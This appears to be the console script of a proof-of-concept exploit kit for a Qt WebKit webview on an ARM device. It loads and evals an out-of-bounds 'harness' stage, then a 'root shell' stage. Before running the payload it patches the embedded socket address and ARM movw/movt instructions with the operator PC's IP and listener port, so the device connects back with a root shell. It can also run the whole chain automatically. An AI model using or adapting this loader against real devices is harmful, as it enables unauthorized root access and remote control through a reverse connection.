// console.js - WebView console: loads the exploit chain, prints a live log.
// Plain console interface: no buttons, no panels.
// ES5 only: the webview is Qt WebKit / JSC.
(function () {
  'use strict';

  var cfg = PocConfig.merge(PocConfig.defaults, PocConfig.loadLocal());
  var logEl = null;
  var statusEl = null;
  var busy = false;

  // ------------------------------------------------------------- utilities --
  function hex(n) { return ('00000000' + (n >>> 0).toString(16)).slice(-8); }

  function xhr(method, url, body, ctype, cb) {
    var x = new XMLHttpRequest();
    try { x.open(method, url, true); } catch (e) { cb(0, ''); return; }
    if (ctype) { try { x.setRequestHeader('Content-Type', ctype); } catch (e) {} }
    x.onreadystatechange = function () {
      if (x.readyState === 4) cb(x.status, x.responseText || '');
    };
    try { x.send(body || null); } catch (e) { cb(0, ''); }
  }

  // Mirror logs to the PC (server.py keeps them for the next console load).
  function postLog(text) {
    try {
      xhr('POST', '/__result', JSON.stringify({ type: 'log', value: text }),
        'application/json', function () {});
    } catch (e) {}
  }

  function show(msg, cls) {
    var text = String(msg);
    if (!logEl) return;
    var line = document.createElement('div');
    line.className = 'line' + (cls ? ' ' + cls : '');
    if (cfg.timestamps) {
      var t = document.createElement('span');
      t.className = 't';
      t.textContent = new Date().toTimeString().slice(0, 8);
      line.appendChild(t);
    }
    line.appendChild(document.createTextNode(text));
    logEl.appendChild(line);
    while (logEl.children.length > cfg.logLimit) logEl.removeChild(logEl.firstChild);
    logEl.scrollTop = logEl.scrollHeight;
  }

  function log(msg, cls) {
    show(msg, cls);
    postLog(String(msg));
  }

  function setStatus(s) {
    if (statusEl) statusEl.textContent = s;
  }

  // ---------------------------------------------------------------- stages --
  function validIp(s) {
    var p = String(s || '').split('.');
    if (p.length !== 4) return false;
    for (var i = 0; i < 4; i++) {
      if (!/^\d+$/.test(p[i]) || +p[i] > 255) return false;
    }
    return true;
  }

  // ARM movw/movt encoding for a 16-bit immediate.
  function armMov(imm16, isMovt) {
    var base = isMovt ? 0xE3400000 : 0xE3000000;
    return (base | ((imm16 >>> 12) << 16) | (imm16 & 0xfff)) >>> 0;
  }

  function patchRootSource(src) {
    if (!validIp(cfg.pcIp) && /^\d+\.\d+\.\d+\.\d+$/.test(location.hostname)) {
      cfg.pcIp = location.hostname; // page loaded by IP: use it
    }
    if (!validIp(cfg.pcIp)) {
      log('X PC IP unknown - set pcIp in config.jsonc', 'err');
      return src;
    }
    var ip = String(cfg.pcIp).split('.');
    var port = cfg.listeners.drop.port & 0xffff;
    // sockaddr_in stores the port in network byte order
    var portNet = (((port >> 8) & 0xff) | ((port & 0xff) << 8)) & 0xffff;
    var ipNum = ((parseInt(ip[0], 10) | (parseInt(ip[1], 10) << 8) |
                (parseInt(ip[2], 10) << 16) | (parseInt(ip[3], 10) << 24))) >>> 0;
    var w0 = (2 | (portNet << 16)) >>> 0;

    // 1. the stub's own fallback sockaddr
    src = src.replace(/wr64\(SOCK2, 0x[0-9a-fA-F]+, 0x[0-9a-fA-F]+\);/,
      'wr64(SOCK2, 0x' + hex(w0) + ', 0x' + hex(ipNum) + ');');

    // 2. the embedded drop payload builds its own sockaddr with movw/movt:
    //    movw ip.lo / movt ip.hi / movt port
    var known = {
      '0xe300000a': armMov(ipNum & 0xffff, false),
      '0xe3400100': armMov((ipNum >>> 16) & 0xffff, true),
      '0xe3470211': armMov(portNet, true)
    };
    src = src.replace(/0x[0-9a-fA-F]{8}/g, function (t) {
      var v = known[t.toLowerCase()];
      return v === undefined ? t : '0x' + hex(v);
    });
    return src;
  }

  function runStage(label, url, patch, cb) {
    log('> ' + label, 'stage');
    setStatus('running: ' + label);
    if (cfg.verboseLogs) log('  loading ' + url, 'dim');
    xhr('GET', url, null, null, function (st, src) {
      if (st !== 200) {
        log('X ' + label + ': HTTP ' + st + ' loading ' + url, 'err');
        setStatus('failed: ' + label);
        cb(null);
        return;
      }
      if (patch) src = patch(src);
      var r;
      try {
        r = (0, eval)(src);
      } catch (e) {
        log('X ' + label + ' threw: ' + e, 'err');
        setStatus('threw: ' + label);
        cb(null);
        return;
      }
      var text = String(r);
      var bad = /(^|\s)(ERR|FAIL|THREW|NO_|NOSYM)/.test(text);
      log(text, bad ? 'err' : 'ok');
      setStatus(bad ? 'error in ' + label : label + ' done');
      cb(r);
    });
  }

  function runHarness(cb) {
    runStage('OOB harness', cfg.exploit.harness, null, cb);
  }

  function runRoot() {
    if (!window.__nc) {
      log('X root shell needs the OOB harness first (window.__nc missing)', 'err');
      return;
    }
    log('external terminal: ' +
      (cfg.listeners.externalTerm.enabled
        ? 'enabled on :' + cfg.listeners.externalTerm.port
        : 'disabled (config)'), 'dim');
    runStage('root shell', cfg.exploit.root, patchRootSource, function () {});
  }

  function runAll() {
    if (busy) return;
    busy = true;
    runHarness(function (r) {
      busy = false;
      if (r && String(r).indexOf('NC RESULT') === 0) runRoot();
      else log('harness did not produce NC RESULT - not running root', 'dim');
    });
  }

  // ------------------------------------------------------------------ boot --
  function mount() {
    logEl = document.getElementById('log');
    statusEl = document.getElementById('status');
    if (statusEl) statusEl.textContent = 'idle';
  }

  function loadConfig(cb) {
    xhr('GET', '/__config', null, null, function (st, body) {
      if (st === 200) {
        try { cfg = PocConfig.merge(cfg, JSON.parse(body)); } catch (e) {}
      }
      cb();
    });
  }

  // Follow the bridge event stream: logs keep appearing after a relaunch.
  function watchEvents(since) {
    xhr('GET', '/__wait?since=' + since, null, null, function (st, body) {
      var next = since;
      if (st === 200) {
        try {
          var j = JSON.parse(body);
          (j.events || []).forEach(function (ev) {
            if (ev.type === 'log' || ev.type === 'result') {
              show(ev.type + ': ' + ev.value, 'dim');
            }
          });
          next = (typeof j.total === 'number') ? j.total : since;
        } catch (e) {}
      }
      setTimeout(function () { watchEvents(next); }, 1000);
    });
  }

  window.PocConsole = {
    log: log,
    runAll: runAll,
    runHarness: runHarness,
    runRoot: runRoot,
    config: function () { return cfg; }
  };

  // Capture uncaught exploit errors in the log.
  window.onerror = function (msg, src, line) {
    log('X onerror: ' + msg + ' (' + (src || '?') + ':' + (line || '?') + ')', 'err');
  };

  // Surface anything posted to the dev bridge (/__result).
  (function hookXhr() {
    var XO = XMLHttpRequest.prototype.open;
    var XS = XMLHttpRequest.prototype.send;
    XMLHttpRequest.prototype.open = function (m, u) {
      this.__pocUrl = String(u);
      return XO.apply(this, arguments);
    };
    XMLHttpRequest.prototype.send = function (b) {
      if (b && this.__pocUrl && this.__pocUrl.indexOf('/__result') >= 0) {
        try {
          var j = JSON.parse(b);
          if (j && j.type !== 'log' && j.value !== undefined) {
            show('[bridge] ' + j.value, 'dim');
          }
        } catch (e) {}
      }
      return XS.apply(this, arguments);
    };
  })();

  loadConfig(function () {
    mount();
    xhr('GET', '/__state', null, null, function (st, body) {
      var since = 0;
      if (st === 200) {
        try {
          var j = JSON.parse(body);
          (j.recentLogs || []).forEach(function (l) {
            var p = String(l).split('\t');
            show('history[' + p[0] + ']: ' + p.slice(1).join('\t'), 'dim');
          });
          since = j.events || 0;
        } catch (e) {}
      }
      watchEvents(since);
    });
    if (cfg.autoRun) setTimeout(runAll, 1500);
  });
})();
